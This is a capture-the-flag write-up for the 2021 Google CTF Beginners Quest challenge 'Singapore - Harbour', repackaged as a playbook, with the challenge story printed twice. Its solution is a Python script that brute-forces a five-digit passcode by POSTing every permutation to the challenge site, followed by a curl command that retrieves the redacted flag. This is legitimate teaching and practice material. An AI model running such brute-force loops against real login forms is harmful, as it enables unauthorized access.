# Singapore - Harbour

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-BEFB08BE95F2B023`
> Repository: Dvd848/CTFs
> Original path: 2021_GoogleCTF_BQ/12_Singapore_-_Harbour.md
> Source: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2021_GoogleCTF_BQ/12_Singapore_-_Harbour.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** 2021 GoogleCTF BQ
**Difficulty:** 

## Description

Boy this has been a tough journey, you had luck that you entered a box that contained some food. You hear foul voices and feel that some people pick up your box, and carry it to another place. When the voices disappear, you take the chance to escape. You have successfully arrived in Singapore. You find a peaceful café, order a cup of tea and charge your cell phone. PLING, you’ve received another text message from the boss: "I pretend that I don’t know where you are, but I do. You’ll have to forgive me, but I’ve had a tracker on you all the time. You have finally reached Singapore, find "M/S. Revenger" and sneak onboard, it will take you to our enemy's hidden island, make it quick, the ship is leaving the harbor soon, I count on you AGENT!." Look, overthere "M/S Revenger", you have to get closer! Hmm, but it seems quite guarded. You will have to swim! You go away from the ship and dive in

## Concept

Boy this has been a tough journey, you had luck that you entered a box that contained some food. You hear foul voices and feel that some people pick up your box, and carry it to another place. When the voices disappear, you take the chance to escape. You have successfully arrived in Singapore. You find a peaceful café, order a cup of tea and charge your cell phone. PLING, you’ve received another text message from the boss: "I pretend that I don’t know where you are, but I do. You’ll have to forgive me, but I’ve had a tracker on you all the time. You have finally reached Singapore, find "M/S. Revenger" and sneak onboard, it will take you to our enemy's hidden island, make it quick, the ship is leaving the harbor soon, I count on you AGENT!." Look, overthere "M/S Revenger", you have to get closer! Hmm, but it seems quite guarded. You will have to swim! You go away from the ship and dive in

## Objective

Reproduce the documented solution for Singapore - Harbour and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution

## Tools

curl, python, pwntools

## Phases

### exploitation: Solution

The attached website displays the following: We'll just try all possibilities: After a short while we get the combination:

```python
from pwn import *

import requests
import itertools

keys = [3, 5, 7, 8, 0]

with log.progress("Brute-forcing combination") as p:
    for permutation in itertools.permutations(keys):
        passcode = "".join(map(str, permutation))
        p.status(f"Trying {passcode}")
        r = requests.post("https://old-lock-web.2021.ctfcompetition.com/", data = {"v": passcode})
        if not "that's not it" in r.text:
            log.info(f"Found code: {passcode}")
            break
```

**Expected:** ┌──(user@kali)-[/media/sf_CTFs/google/12_Singapore_-_Harbour]
└─$ python3 solve.py
[/] Brute-forcing combination: Trying 87053
[*] Found code: 87053

┌──(user@kali)-[/media/sf_CTFs/google/12_Singapore_-_Harbour]
└─$ curl 'https://old-lock-web.2021.ctfcompetition.com/' -s --data-raw 'v=87053' | grep CTF
Got it!<REDACTED_FLAG>

## Source

- Repository: `Dvd848/CTFs`
- Path: `2021_GoogleCTF_BQ/12_Singapore_-_Harbour.md`
- Commit: `eaad41f2cb9679fd9be8ce6ab36018ec48008228`
- URL: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2021_GoogleCTF_BQ/12_Singapore_-_Harbour.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
